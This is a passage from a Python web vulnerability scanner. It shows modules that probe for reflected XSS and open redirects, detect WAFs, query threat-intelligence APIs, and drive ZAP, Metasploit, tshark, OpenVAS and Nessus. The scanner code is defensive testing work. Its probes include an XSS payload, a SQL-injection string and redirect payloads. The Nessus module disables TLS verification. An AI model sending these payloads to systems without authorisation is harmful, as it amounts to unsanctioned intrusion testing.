        sig = (ep.split("?")[0], pname, method)
        if sig in seen:
            continue
        seen.add(sig)
        for pl in payloads:
            r = _ep_request(ep, params, pname, pl, method)
            if r is None:
                continue
            ctype = r.headers.get("Content-Type", "").lower()
            if "html" not in ctype and "html" not in r.text[:200].lower():
                continue
            # The dangerous markup (angle brackets around our marker) must survive un-encoded.
            needle = pl.split(marker, 1)[1]  # e.g. "<svg/onload=alert(1)>"
            if (marker + needle) in r.text and "<" in needle:
                found = True
                loc = f"{method} {ep.split('?')[0]} [{pname}]"
                vuln(f"Reflected XSS {loc} — payload reflected un-encoded", "High")
                add("xss", {"param": pname, "payload": pl, "type": "Reflected",
                    "confirmed": True, "severity": "High",
                    "title": f"Reflected Cross-Site Scripting CONFIRMED [{pname}]",
                    "description": f"Input to '{pname}' at {ep.split('?')[0]} ({method}) is reflected into the "
                                   f"HTML response without encoding, so injected markup executes in the browser.",
                    "recommendation": "Context-aware output encoding (HTML-escape). Apply a strict Content-Security-Policy.",
                    "url": ep.split("?")[0],
                    "evidence": f"Payload {pl!r} reflected verbatim in the response body.",
                    "curl_cmd": f"curl -s '{ep.split('?')[0]}?{pname}={quote(pl)}'"})
                break
    return found


def probe_redirect_targets(url):
    """Open redirect: inject an external sentinel host and check the Location header."""
    found = False
    sentinel = "wsredir.example"
    payloads = [f"http://{sentinel}/", f"https://{sentinel}/", f"//{sentinel}/",
                f"/\\{sentinel}/", f"https:/{sentinel}"]
    seen = set()
    for ep, params, pname, method in _iter_injection_points(url):
        sig = (ep.split("?")[0], pname, method)
        if sig in seen:
            continue
        seen.add(sig)
        for pl in payloads:
            r = _ep_request(ep, params, pname, pl, method)
            if r is None:
                continue
            loc = r.headers.get("Location", "")
            if not loc or not (300 <= r.status_code < 400):
                continue
            host = urlparse(loc if "//" in loc else "//" + loc.lstrip("/\\")).netloc.lower()
            if sentinel in host:
                found = True
                where = f"{method} {ep.split('?')[0]} [{pname}]"
                vuln(f"Open Redirect {where} → {loc[:60]}", "Medium")
                add("redirect", {"param": pname, "payload": pl,
                    "confirmed": True, "severity": "Medium",
                    "title": f"Open Redirect CONFIRMED [{pname}]",
                    "description": f"Parameter '{pname}' at {ep.split('?')[0]} ({method}) controls the redirect "
                                   f"target; it was redirected to the external host '{sentinel}'.",
                    "recommendation": "Allow redirects only to a server-side allowlist of paths/hosts; reject absolute external URLs.",
                    "url": ep.split("?")[0],
                    "evidence": f"HTTP {r.status_code} Location: {loc}",
                    "curl_cmd": f"curl -s -I '{ep.split('?')[0]}?{pname}={quote(pl)}'"})
                break
    return found


def _is_ip_or_local(host):
    """True when host is an IP address, localhost, or otherwise not a real
    registrable domain — used to skip DNS/email/OSINT recon that is
    meaningless (and noisy) against such targets."""
    if not host:
        return True
    h = host.split(":")[0].strip().lower().rstrip(".")
    if h in ("localhost", "0.0.0.0", "::1"):
        return True
    import ipaddress
    try:
        ipaddress.ip_address(h)
        return True
    except ValueError:
        pass
    if "." not in h or h.endswith((".local", ".internal", ".localhost", ".test", ".example")):
        return True
    return False

# ─── Banner ────────────────────────────────────────────────────────
def banner():
    print(Fore.RED+Style.BRIGHT+r"""
██╗    ██╗███████╗██████╗ ███████╗ ██████╗ █████╗ ███╗   ██╗    ██████╗ ██████╗  ██████╗
██║    ██║██╔════╝██╔══██╗██╔════╝██╔════╝██╔══██╗████╗  ██║    ██╔══██╗██╔══██╗██╔═══██╗
██║ █╗ ██║█████╗  ██████╔╝███████╗██║     ███████║██╔██╗ ██║    ██████╔╝██████╔╝██║   ██║
██║███╗██║██╔══╝  ██╔══██╗╚════██║██║     ██╔══██║██║╚██╗██║    ██╔═══╝ ██╔══██╗██║   ██║
╚███╔███╔╝███████╗██████╔╝███████║╚██████╗██║  ██║██║ ╚████║    ██║     ██║  ██║╚██████╔╝
 ╚══╝╚══╝ ╚══════╝╚═════╝ ╚══════╝ ╚═════╝╚═╝  ╚═╝╚═╝  ╚═══╝    ╚═╝     ╚═╝  ╚═╝ ╚═════╝
"""+Style.RESET_ALL)
    print(f"  {Fore.WHITE}{'─'*68}{Style.RESET_ALL}")
    print(f"  {Fore.CYAN}  Professional Web Security Scanner{Style.RESET_ALL}  {Fore.YELLOW}v{VERSION}{Style.RESET_ALL}")
    print(f"  {Fore.WHITE}  90 Modules  |  CVSS v3.1 · OWASP · CWE  |  LLM Triage · OpenAPI · PDF{Style.RESET_ALL}")
    print(f"  {Fore.WHITE}{'─'*68}{Style.RESET_ALL}\n")

# ═══ MODULE 0 — WAF DETECTION (v9.0: 30+ signatures) ════════════
def detect_waf(url):
    if _module_skip("waf"): info("Skipping WAF (already done)"); return
    section("MODULE 0 — WAF DETECTION","🛡")
    detected = None
    try:
        r = rget(url)
        hdrs = " ".join(f"{k}: {v}" for k,v in r.headers.items()).lower()
        body = r.text.lower()[:5000]
        for waf, sigs in WAF_SIGS_GLOBAL.items():
            if any(s in hdrs or s in body for s in sigs):
                detected = waf; break
        # Also probe with SQLi payload to trigger WAF block pages
        if not detected:
            try:
                r2 = rget(url + "/?id=1'%20OR%20'1'='1", timeout=5, allow_redirects=False)
                h2 = " ".join(f"{k}: {v}" for k,v in r2.headers.items()).lower()
                b2 = r2.text.lower()[:3000]
                for waf, sigs in WAF_SIGS_GLOBAL.items():
                    if any(s in h2 or s in b2 for s in sigs):
                        detected = waf; break
                if not detected and r2.status_code in (403, 406, 429, 503):
                    detected = "Generic WAF/IPS (block detected)"
            except Exception:
                pass
    except Exception as e:
        err(f"WAF probe: {e}"); _module_done("waf"); return

    if detected:
        warn(f"WAF Detected: {Fore.YELLOW}{detected}{Style.RESET_ALL}")
        warn("Results may be incomplete — WAF may block payloads")
        add("waf",{"waf":detected,"severity":"Info",
            "title":f"WAF Detected: {detected}",
            "description":f"A Web Application Firewall ({detected}) was detected. The scanner tested {len(WAF_SIGS_GLOBAL)} WAF signatures. Some tests may be blocked or return false negatives.",
            "recommendation":"WAF is a good defence layer but not a substitute for fixing underlying vulnerabilities. Test manually with WAF bypass techniques for critical parameters."})
    else:
        info("No WAF detected — direct access to application")
        add("waf",{"waf":"None","severity":"Info",
            "title":"No WAF Detected",
            "description":f"No WAF was detected among {len(WAF_SIGS_GLOBAL)} tested signatures. All vulnerability tests will reach the application directly, giving the most accurate results.",
            "recommendation":"Consider deploying a WAF (Cloudflare, ModSecurity) as an extra security layer."})
    _module_done("waf")

# ═══ MODULE 1 — IP INFO ══════════════════════════════════════════
def get_ip_info(domain):
    if _module_skip("ip_info"): return {}
    section("MODULE 1 — IP INFO & GEOLOCATION","🌐")
    result = {}
    try:
        ip = socket.gethostbyname(domain)
        info(f"Domain    : {domain}")
        info(f"IP Address: {Fore.GREEN}{ip}{Style.RESET_ALL}")
        result["ip"] = ip
        try:
            geo = rget(f"http://ip-api.com/json/{ip}?fields=status,country,regionName,city,isp,org,as,lat,lon")
            d   = geo.json()
            if d.get("status") == "success":
                info(f"Country   : {d.get('country','N/A')} / {d.get('regionName','N/A')}")
                info(f"City      : {d.get('city','N/A')}")
                info(f"ISP       : {d.get('isp','N/A')}")
                info(f"Org       : {d.get('org','N/A')}")
                info(f"ASN       : {d.get('as','N/A')}")
                result.update(d)
        except Exception:
            warn("Geolocation lookup failed")
    except socket.gaierror:
        err(f"Cannot resolve: {domain}")
    _module_done("ip_info")
    return result

# ═══ MODULE 81 — THREAT INTELLIGENCE API (v11.8: VT/Shodan/AbuseIPDB/URLScan) ══

def _vt_check(target_url, api_key):
    """VirusTotal v3 API — URL reputation (70+ AV engines)."""
    try:
        import base64
        url_id = base64.urlsafe_b64encode(target_url.encode()).rstrip(b"=").decode()
        r = rget(f"https://www.virustotal.com/api/v3/urls/{url_id}",
                 headers={"x-apikey": api_key}, timeout=20)
        if r.status_code == 200:
            attrs = r.json().get("data",{}).get("attributes",{})
            stats = attrs.get("last_analysis_stats",{})
            malicious  = stats.get("malicious", 0)
            suspicious = stats.get("suspicious", 0)
            total      = sum(stats.values()) or 1
            info(f"VirusTotal: {malicious} malicious | {suspicious} suspicious | {total} engines")
            if malicious > 0 or suspicious > 0:
                sev = "Critical" if malicious >= 5 else "High" if malicious > 0 else "Medium"
                add("threat_intel", {
                    "title":f"VirusTotal: {malicious} malicious / {suspicious} suspicious detections",
                    "severity": sev,
                    "url": target_url,
                    "description":(f"VirusTotal scanned {total} AV engines. "
                                   f"Malicious: {malicious}, Suspicious: {suspicious}. "
                                   f"Stats: {stats}"),
                    "evidence": str(stats),
                    "recommendation":("Investigate flagged content. Remove or remediate malicious code. "
                                      "Full report: https://www.virustotal.com"),
                    "owasp":"A09:2021","cwe":"CWE-693","cvss_score":8.5,
                })
                warn(f"VirusTotal: FLAGGED — {malicious} malicious | {suspicious} suspicious")
            else:
                good(f"VirusTotal: Clean ({total} engines — 0 detections)")
        elif r.status_code == 404:
            # Submit for first-time analysis
            r2 = requests.post("https://www.virustotal.com/api/v3/urls",
                               headers={"x-apikey": api_key},
                               data={"url": target_url}, timeout=15)
            if r2.status_code == 200:
                info("VirusTotal: URL submitted for analysis (not cached yet — check results in ~1 min)")
            else:
                info(f"VirusTotal: Submission status {r2.status_code}")
        elif r.status_code == 429:
            warn("VirusTotal: Rate limit hit (free: 4 req/min). Skipping.")
        elif r.status_code == 401:
            warn("VirusTotal: Invalid API key")
        else:
            warn(f"VirusTotal: HTTP {r.status_code}")
    except Exception as _e:
        warn(f"VirusTotal check error: {_e}")


def _shodan_check(ip, api_key):
    """Shodan API — open ports, service banners, known CVEs."""
    try:
        r = requests.get(f"https://api.shodan.io/shodan/host/{ip}",
                         params={"key": api_key}, timeout=20)
        if r.status_code == 200:
            data    = r.json()
            ports   = data.get("ports", [])
            vulns   = data.get("vulns", {})
            org     = data.get("org",          "Unknown")
            country = data.get("country_name", "Unknown")
            hostnames = data.get("hostnames", [])
            info(f"Shodan: {ip} | Org={org} | {country} | Ports={ports}")
            if hostnames:
                info(f"Shodan: Hostnames: {hostnames}")
            # Open ports finding
            if ports:
                add("shodan_intel", {
                    "title": f"Shodan: {len(ports)} open port(s) on {ip}",
                    "severity": "Info",
                    "url": ip,
                    "description":(f"Shodan passive scan found {len(ports)} open ports on {ip}. "
                                   f"Org: {org} | Country: {country} | Hostnames: {hostnames}"),
                    "evidence": f"Ports: {ports}",
                    "recommendation":("Close unused ports. Restrict access with firewall rules. "
                                      "Nginx: allow specific IP ranges; deny all."),
                    "owasp":"A05:2021","cwe":"CWE-16","cvss_score":5.0,
                })
            # CVE finding
            if vulns:
                cve_list = sorted(vulns.keys())
                add("shodan_intel", {
                    "title": f"Shodan: {len(cve_list)} known CVE(s) on {ip}",
                    "severity": "Critical",
                    "url": ip,
                    "description":(f"Shodan found {len(cve_list)} public CVEs on {ip}: "
                                   f"{', '.join(cve_list[:10])}"
                                   + (" ..." if len(cve_list)>10 else "")),
                    "evidence": f"CVEs: {cve_list}",
                    "recommendation":("Patch listed CVEs immediately. Apply security updates. "
                                      "Subscribe to vendor advisories."),
                    "owasp":"A06:2021","cwe":"CWE-937","cvss_score":9.8,
                })
                warn(f"Shodan: {len(cve_list)} CVEs: {', '.join(cve_list[:5])}")
            else:
                good(f"Shodan: No known CVEs on {ip}")
        elif r.status_code == 404:
            info(f"Shodan: No scan data for {ip}")
        elif r.status_code == 401:
            warn("Shodan: Invalid API key")
        elif r.status_code == 429:
            warn("Shodan: Rate limit hit (free: 100 queries/month)")
        else:
            warn(f"Shodan: HTTP {r.status_code}")
    except Exception as _e:
        warn(f"Shodan check error: {_e}")


def _abuseipdb_check(ip, api_key):
    """AbuseIPDB API — IP reputation / blacklist confidence score."""
    try:
        r = requests.get("https://api.abuseipdb.com/api/v2/check",
                         params={"ipAddress": ip, "maxAgeInDays": 90, "verbose": True},
                         headers={"Key": api_key, "Accept": "application/json"},
                         timeout=15)
        if r.status_code == 200:
            data    = r.json().get("data", {})
            score   = data.get("abuseConfidenceScore", 0)
            reports = data.get("totalReports", 0)
            country = data.get("countryCode", "?")
            isp     = data.get("isp", "?")
            last_at = data.get("lastReportedAt", "Never")
            info(f"AbuseIPDB: {ip} | Score={score}% | Reports={reports} | {country} | {isp}")
            if score >= 25:
                sev = "Critical" if score >= 75 else "High" if score >= 50 else "Medium"
                add("threat_intel", {
                    "title": f"AbuseIPDB: {ip} has {score}% abuse confidence score",
                    "severity": sev,
                    "url": ip,
                    "description":(f"AbuseIPDB confidence: {score}% | Total reports: {reports} | "
                                   f"Country: {country} | ISP: {isp} | Last reported: {last_at}"),
                    "evidence": f"Score: {score}% | Reports: {reports} | Last: {last_at}",
                    "recommendation":("Block this IP at firewall/WAF level if it is external. "
                                      "If this is your server IP, check for compromise or abuse."),
                    "owasp":"A09:2021","cwe":"CWE-693","cvss_score":7.5,
                })
                warn(f"AbuseIPDB: {score}% abuse score | {reports} reports in 90 days")
            else:
                good(f"AbuseIPDB: Clean — {score}% score | {reports} reports")
        elif r.status_code == 429:
            warn("AbuseIPDB: Rate limit hit (free: 1000/day)")
        elif r.status_code == 401:
            warn("AbuseIPDB: Invalid API key")
        else:
            warn(f"AbuseIPDB: HTTP {r.status_code}")
    except Exception as _e:
        warn(f"AbuseIPDB check error: {_e}")


def _urlscan_check(target_url, api_key):
    """URLScan.io API — passive scan lookup + optional submission."""
    try:
        domain = urlparse(target_url).hostname or target_url
        # Search for existing scans
        r = requests.get("https://urlscan.io/api/v1/search/",
                         params={"q": f"domain:{domain}", "size": 5},
                         headers={"API-Key": api_key},
                         timeout=15)
        if r.status_code == 200:
            results = r.json().get("results", [])
            info(f"URLScan.io: {len(results)} previous scans for {domain}")
            if results:
                latest  = results[0]
                scan_id = latest.get("_id","")
                verdict = latest.get("verdicts", {}).get("overall", {})
                score      = verdict.get("score", 0)
                malicious  = verdict.get("malicious", False)
                categories = verdict.get("categories", [])
                link = f"https://urlscan.io/result/{scan_id}/"
                if malicious or score > 50:
                    add("threat_intel", {
                        "title": f"URLScan.io: {domain} flagged ({'malicious' if malicious else 'suspicious'})",
                        "severity": "High" if malicious else "Medium",
                        "url": target_url,
                        "description":(f"URLScan.io verdict: score={score}, malicious={malicious}, "
                                       f"categories={categories}"),
                        "evidence": f"Scan report: {link}",
                        "recommendation": f"Review full scan report: {link}",
                        "owasp":"A09:2021","cwe":"CWE-693","cvss_score":7.0,
                    })
                    warn(f"URLScan.io: score={score} | malicious={malicious} | {link}")
                else:
                    good(f"URLScan.io: Clean (score={score}) | {link}")
            else:
                # Submit new private scan
                r2 = requests.post("https://urlscan.io/api/v1/scan/",
                                   headers={"API-Key": api_key, "Content-Type":"application/json"},
                                   json={"url": target_url, "visibility":"private"},
                                   timeout=15)
                if r2.status_code == 200:
                    uuid = r2.json().get("uuid","")
                    info(f"URLScan.io: Submitted — https://urlscan.io/result/{uuid}/ (ready in ~30s)")
                else:
                    info(f"URLScan.io: Submission status {r2.status_code}")
        elif r.status_code == 429:
            warn("URLScan.io: Rate limit hit (free: 100/hr)")
        elif r.status_code == 400:
            warn("URLScan.io: Bad request")
        else:
            warn(f"URLScan.io: HTTP {r.status_code}")
    except Exception as _e:
        warn(f"URLScan.io check error: {_e}")


def api_intelligence_scan(url, domain, ip,
                           vt_key=None, shodan_key=None,
                           abuseipdb_key=None, urlscan_key=None):
    """MODULE 81 — External Threat Intelligence (VirusTotal/Shodan/AbuseIPDB/URLScan.io).
    API keys read from env vars — never hardcoded.
    Set: VT_API_KEY, SHODAN_API_KEY, ABUSEIPDB_KEY, URLSCAN_KEY
    """
    if _module_skip("api_intel"): info("Skipping API Intel (already done)"); return

    _tasks = []
    if vt_key:
        _tasks.append(lambda: _vt_check(url, vt_key))
    if shodan_key and ip:
        _tasks.append(lambda: _shodan_check(ip, shodan_key))
    if abuseipdb_key and ip:
        _tasks.append(lambda: _abuseipdb_check(ip, abuseipdb_key))
    if urlscan_key:
        _tasks.append(lambda: _urlscan_check(url, urlscan_key))

    if not _tasks:
        info("API Intelligence: No keys configured — skipping"); return

    with ThreadPoolExecutor(max_workers=4) as _ap:
        _futs = [_ap.submit(t) for t in _tasks]
        for _f in as_completed(_futs): _pass(_f)

    _module_done("api_intel")


# ═══ MODULE 82 — OWASP ZAP INTEGRATION (v11.9) ══════════════════════

def _find_zap():
    """Find ZAP executable path."""
    import shutil
    for _cmd in ["zap.sh", "zaproxy", "zap-cli", "zap"]:
        _p = shutil.which(_cmd)
        if _p:
            return _p
    return None

def zap_scan(url):
    """MODULE 82 — OWASP ZAP automated vulnerability scan.
    Install: sudo apt install zaproxy
    """
    if _module_skip("zap_scan"): info("Skipping ZAP scan (already done)"); return
    _zap = _find_zap()
    if not _zap:
        info("ZAP Scan: zaproxy not found — install: sudo apt install zaproxy")
        _module_done("zap_scan"); return
    info(f"ZAP Scan: Using {_zap} on {url}")
    _out = f"/tmp/_zap_out_{int(time.time())}.xml"
    try:
        _cmd = [_zap, "-cmd", "-quickurl", url, "-quickout", _out, "-quickprogress"]
        _res = subprocess.run(_cmd, capture_output=True, text=True, timeout=180)
        if os.path.exists(_out) and os.path.getsize(_out) > 0:
            _parse_zap_xml(_out)
        else:
            _stdout = (_res.stdout or "") + (_res.stderr or "")
            _zap_text_findings(_stdout)
    except subprocess.TimeoutExpired:
        warn("ZAP Scan: Timeout after 3 minutes")
    except Exception as _e:
        info(f"ZAP Scan error: {_e}")
    finally:
        if os.path.exists(_out):
            try: os.remove(_out)
            except: pass
    _module_done("zap_scan")

def _parse_zap_xml(_path):
    """Parse ZAP XML report and add findings."""
    try:
        import xml.etree.ElementTree as ET
        _tree = ET.parse(_path)
        _root = _tree.getroot()
        _count = 0
        for _alert in _root.iter("alertitem"):
            _name = _alert.findtext("alert") or _alert.findtext("name") or "ZAP Finding"
            _risk = _alert.findtext("riskcode") or "1"
            _desc = _alert.findtext("desc") or ""
            _sol  = _alert.findtext("solution") or ""
            _uri  = _alert.findtext("uri") or ""
            _ri   = int(_risk) if _risk.isdigit() else 1
            _sev  = "Critical" if _ri >= 3 else ("High" if _ri == 2 else ("Medium" if _ri == 1 else "Low"))
            add("zap_scan", {
                "type": f"ZAP: {_name}",
                "severity": _sev,
                "evidence": f"URI: {_uri}" if _uri else _desc[:120],
                "detail": _sol[:200] if _sol else _desc[:200],
                "confirmed": _ri >= 2,
            })
            _count += 1
        (good if _count == 0 else warn)(f"ZAP Scan: {_count} findings")
    except Exception as _e:
        info(f"ZAP XML parse error: {_e}")

def _zap_text_findings(_text):
    """Parse ZAP text/CLI output for findings."""
    _count = 0
    for _line in _text.splitlines():
        if "FAIL" in _line or ("WARN" in _line and "ZAP" in _line):
            warn(f"ZAP: {_line.strip()[:150]}")
            add("zap_scan", {"type": "ZAP Finding", "severity": "Medium",
                "evidence": _line.strip()[:150], "confirmed": False})
            _count += 1
    if not _count:
        info("ZAP Scan: No output or no issues detected")


# ═══ MODULE 83 — METASPLOIT HTTP AUXILIARY (v11.9) ═══════════════════

def msf_http_scan(url, domain, ip):
    """MODULE 83 — Metasploit HTTP auxiliary modules (non-destructive scanning).
    Install: sudo apt install metasploit-framework
    """
    if _module_skip("msf_scan"): info("Skipping Metasploit scan (already done)"); return
    import shutil
    if not shutil.which("msfconsole"):
        info("Metasploit: msfconsole not found — install: sudo apt install metasploit-framework")
        _module_done("msf_scan"); return
    _port = "443" if url.startswith("https") else "80"
    _ssl  = "true" if url.startswith("https") else "false"
    _rhost = ip or domain
    _modules = [
        ("auxiliary/scanner/http/http_version", f"set RHOSTS {_rhost}; set RPORT {_port}; set SSL {_ssl}"),
        ("auxiliary/scanner/http/options",      f"set RHOSTS {_rhost}; set RPORT {_port}; set SSL {_ssl}"),
        ("auxiliary/scanner/http/robots_txt",   f"set RHOSTS {_rhost}; set RPORT {_port}; set SSL {_ssl}"),
        ("auxiliary/scanner/http/http_header",  f"set RHOSTS {_rhost}; set RPORT {_port}; set SSL {_ssl}"),
    ]
    info(f"Metasploit: Running {len(_modules)} HTTP auxiliary modules on {_rhost}")
    _results = []
    for _mod, _opts in _modules:
        try:
            _rc = f"use {_mod}\n{_opts}\nrun\nexit\n"
            _r = subprocess.run(["msfconsole", "-q", "-x", _rc],
                                capture_output=True, text=True, timeout=90)
            _results.append((_mod.split("/")[-1], _r.stdout or ""))
        except subprocess.TimeoutExpired:
            info(f"Metasploit: {_mod} timed out")
        except Exception as _e:
            info(f"Metasploit: {_e}")
    _parse_msf_output(_results)
    _module_done("msf_scan")

def _parse_msf_output(_results):
    """Parse Metasploit auxiliary output for findings."""
    _count = 0
    for _mod_name, _out in _results:
        for _line in _out.splitlines():
            _l = _line.strip()
            if not _l: continue
            if any(_kw in _l for _kw in ["TRACE", "PUT", "DELETE", "CONNECT"]) and "HTTP" in _l:
                warn(f"MSF {_mod_name}: Dangerous HTTP method: {_l[:120]}")
                add("msf_scan", {"type": f"Dangerous HTTP Method [{_mod_name}]",
                    "severity": "Medium", "evidence": _l[:150], "confirmed": True})
                _count += 1
            elif "Server:" in _l and any(_s in _l.lower() for _s in ["apache", "nginx", "iis", "lighttpd"]):
                add("msf_scan", {"type": f"Server Version Disclosure [{_mod_name}]",
                    "severity": "Low", "evidence": _l[:150], "confirmed": True})
                _count += 1
            elif "[+]" in _l and len(_l) > 10:
                add("msf_scan", {"type": f"MSF Finding [{_mod_name}]",
                    "severity": "Low", "evidence": _l[:150], "confirmed": False})
                _count += 1
    (good if _count == 0 else warn)(f"Metasploit: {_count} issues found via auxiliary scan")


# ═══ MODULE 84 — TSHARK TRAFFIC ANALYSIS (v11.9) ════════════════════

def tshark_capture(url, domain, ip):
    """MODULE 84 — tshark network traffic capture and analysis.
    Install: sudo apt install tshark
    Requires: root or tshark group membership
    """
    if _module_skip("traffic_capture"): info("Skipping tshark (already done)"); return
    import shutil
    if not shutil.which("tshark"):
        info("tshark: Not found — install: sudo apt install tshark")
        _module_done("traffic_capture"); return
    _target_ip = ip or domain
    _cap_file = f"/tmp/_cap_{int(time.time())}.pcap"
    info(f"tshark: Capturing traffic to {_target_ip} for 15s...")
    try:
        subprocess.run(
            ["tshark", "-i", "any", "-a", "duration:15",
             "-f", f"host {_target_ip}", "-w", _cap_file, "-q"],
            capture_output=True, timeout=20
        )
    except (subprocess.TimeoutExpired, Exception):
        pass  # capture ended or iface issue
    if not os.path.exists(_cap_file) or os.path.getsize(_cap_file) == 0:
        info("tshark: No capture data (requires root/tshark group — run: sudo usermod -aG wireshark $USER)")
        _module_done("traffic_capture"); return
    _analyse_pcap(_cap_file, _target_ip)
    try: os.remove(_cap_file)
    except: pass
    _module_done("traffic_capture")

def _analyse_pcap(_cap_file, _target):
    """Analyse pcap file for security issues."""
    try:
        # Check for cleartext HTTP
        _r1 = subprocess.run(
            ["tshark", "-r", _cap_file, "-Y", "http.request", "-T", "fields",
             "-e", "http.request.method", "-e", "http.host", "-e", "http.request.uri"],
            capture_output=True, text=True, timeout=30
        )
        _http = [l for l in _r1.stdout.splitlines() if l.strip()]
        if _http:
            warn(f"tshark: {len(_http)} cleartext HTTP requests detected to {_target}")
            add("traffic_capture", {"type": "Cleartext HTTP Traffic",
                "severity": "High",
                "evidence": f"{len(_http)} unencrypted HTTP requests captured",
                "confirmed": True})
        # Check for POST/FTP/Telnet
        _r2 = subprocess.run(
            ["tshark", "-r", _cap_file, "-Y",
             "http.request.method == \"POST\" or ftp or telnet",
             "-T", "fields", "-e", "frame.number"],
            capture_output=True, text=True, timeout=30
        )
        if _r2.stdout.strip():
            warn("tshark: POST/FTP/Telnet traffic detected — credential exposure risk")
            add("traffic_capture", {"type": "Credential Exposure Risk",
                "severity": "Critical",
                "evidence": "POST/FTP/Telnet frames in capture — credentials may be in plaintext",
                "confirmed": True})
        if not _http and not _r2.stdout.strip():
            good("tshark: No cleartext or sensitive traffic detected")
    except Exception as _e:
        info(f"tshark analysis error: {_e}")


# ═══ MODULE 85 — OPENVAS/GVM SCAN (v11.9) ════════════════════════════

def openvas_scan(url, domain, ip):
    """MODULE 85 — OpenVAS/GVM network vulnerability scan.
    Install: sudo apt install gvm && sudo gvm-setup
    Set env vars: OPENVAS_HOST (default 127.0.0.1), OPENVAS_USER, OPENVAS_PASS
    """
    if _module_skip("openvas_scan"): info("Skipping OpenVAS (already done)"); return
    import shutil, re as _re
    _cli = shutil.which("gvm-cli") or shutil.which("omp")
    if not _cli:
        info("OpenVAS: gvm-cli not found — install: sudo apt install gvm && sudo gvm-setup")
        _module_done("openvas_scan"); return
    _host = os.environ.get("OPENVAS_HOST", "127.0.0.1").strip()
    _user = os.environ.get("OPENVAS_USER", "").strip()
    _pass = os.environ.get("OPENVAS_PASS", "").strip()
    if not _user or not _pass:
        info("OpenVAS: Set OPENVAS_HOST, OPENVAS_USER, OPENVAS_PASS env vars to enable")
        _module_done("openvas_scan"); return
    _target_ip = ip or domain
    info(f"OpenVAS: Connecting to GVM at {_host}...")
    try:
        _sock = os.environ.get("OPENVAS_SOCKET", "/run/gvmd/gvmd.sock")
        _use_sudo = not os.access(_sock, os.R_OK)
        if _use_sudo:
            _base = ["sudo", "-u", "_gvm", _cli, "--gmp-username", _user, "--gmp-password", _pass, "socket", "--socketpath", _sock]
        else:
            _base = [_cli, "--gmp-username", _user, "--gmp-password", _pass, "socket", "--socketpath", _sock]
        # Test connection
        _v = subprocess.run(_base + ["--xml", "<get_version/>"], capture_output=True, text=True, timeout=15)
        if "version" not in _v.stdout.lower():
            info(f"OpenVAS: Cannot connect to GVM at {_host}"); _module_done("openvas_scan"); return
        # Create target (port_range required by GVM API)
        _ct = subprocess.run(_base + ["--xml",
            f'<create_target><name>ws_{int(time.time())}</name><hosts>{_target_ip}</hosts>'
            f'<port_range>T:1-1024,U:1-1024</port_range></create_target>'],
            capture_output=True, text=True, timeout=20)
        _tid = _re.search(r'id="([^"]+)"', _ct.stdout)
        if not _tid: info("OpenVAS: Cannot create target"); _module_done("openvas_scan"); return
        # Get scan config (Full and fast)
        _cfg = subprocess.run(_base + ["--xml", "<get_configs/>"], capture_output=True, text=True, timeout=15)
        _cid_m = _re.search(r'id="([0-9a-f-]{30,})"[^>]*>.*?Full and fast', _cfg.stdout, _re.DOTALL)
        _cid = _cid_m.group(1) if _cid_m else "daba56c8-73ec-11df-a475-002264764cea"
        # Create + start task
        _task = subprocess.run(_base + ["--xml",
            f'<create_task><name>WebScan_{domain[:20]}</name>'
            f'<target id="{_tid.group(1)}"/><config id="{_cid}"/></create_task>'],
            capture_output=True, text=True, timeout=20)
        _tkid = _re.search(r'id="([^"]+)"', _task.stdout)
        if not _tkid: info("OpenVAS: Cannot create task"); _module_done("openvas_scan"); return
        subprocess.run(_base + ["--xml", f'<start_task task_id="{_tkid.group(1)}"/>'],
                       capture_output=True, timeout=15)
        info("OpenVAS: Scan started — polling (max 10 min)...")
        _t0 = time.time()
        while time.time() - _t0 < 600:
            time.sleep(30)
            _st = subprocess.run(_base + ["--xml", f'<get_tasks task_id="{_tkid.group(1)}"/>'],
                                 capture_output=True, text=True, timeout=15)
            if "Done" in _st.stdout or "Stopped" in _st.stdout:
                _rr = subprocess.run(_base + ["--xml",
                    f'<get_results filter="task_id={_tkid.group(1)}"/>'],
                    capture_output=True, text=True, timeout=30)
                _parse_openvas_xml(_rr.stdout); break
            _pct = _re.search(r'<progress>(\d+)', _st.stdout)
            if _pct: info(f"OpenVAS: Progress {_pct.group(1)}%...")
        else:
            info("OpenVAS: Scan still running — check GVM dashboard for results")
    except Exception as _e:
        info(f"OpenVAS: {_e}")
    _module_done("openvas_scan")

def _parse_openvas_xml(_xml):
    """Parse OpenVAS XML results and add findings."""
    try:
        import xml.etree.ElementTree as ET
        _root = ET.fromstring(_xml)
        _count = 0
        for _r in _root.iter("result"):
            _name = _r.findtext("name") or "OpenVAS Finding"
            _sv   = _r.findtext("severity") or "0"
            _desc = (_r.findtext("description") or "")[:200]
            _host = _r.findtext("host") or ""
            try: _sv_f = float(_sv)
            except: _sv_f = 0.0
            _sev = "Critical" if _sv_f >= 9 else ("High" if _sv_f >= 7 else ("Medium" if _sv_f >= 4 else "Low"))
            if _sv_f > 0:
                add("openvas_scan", {"type": f"OpenVAS: {_name}", "severity": _sev,
                    "evidence": f"Host: {_host} | CVSS: {_sv}", "detail": _desc,
                    "confirmed": _sv_f >= 7})
                _count += 1
        (good if _count == 0 else warn)(f"OpenVAS: {_count} vulnerabilities found")
    except Exception as _e:
        info(f"OpenVAS parse error: {_e}")


# ═══ MODULE 86 — NESSUS SCAN (v11.9) ════════════════════════════════

def nessus_scan(url, domain, ip):
    """MODULE 86 — Nessus vulnerability scan via REST API.
    Set env vars:
      NESSUS_URL     — e.g. https://localhost:8834
      NESSUS_API_KEY — format: accessKey=XXX;secretKey=YYY
    Install: download from tenable.com (license required)
    """
    if _module_skip("nessus_scan"): info("Skipping Nessus (already done)"); return
    _nurl = os.environ.get("NESSUS_URL", "").strip()
    _nkey = os.environ.get("NESSUS_API_KEY", "").strip()
    if not _nurl or not _nkey:
        info("Nessus: Set NESSUS_URL and NESSUS_API_KEY env vars to enable")
        _module_done("nessus_scan"); return
    _target_ip = ip or domain
    _headers = {"X-ApiKeys": _nkey, "Content-Type": "application/json", "Accept": "application/json"}
    info(f"Nessus: Connecting to {_nurl}...")
    try:
        import urllib3
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        _s = requests.Session()
        _s.verify = False
        _s.headers.update(_headers)
        # Test connection
        _ping = _s.get(f"{_nurl}/server/status", timeout=10)
        if _ping.status_code != 200:
            info(f"Nessus: Cannot connect — HTTP {_ping.status_code}"); _module_done("nessus_scan"); return
        # Get policies
        _pols = _s.get(f"{_nurl}/policies", timeout=10).json().get("policies", [])
        _pol_id = (_pols[0]["id"] if _pols else None)
        # Create scan (Basic Network Scan template UUID)
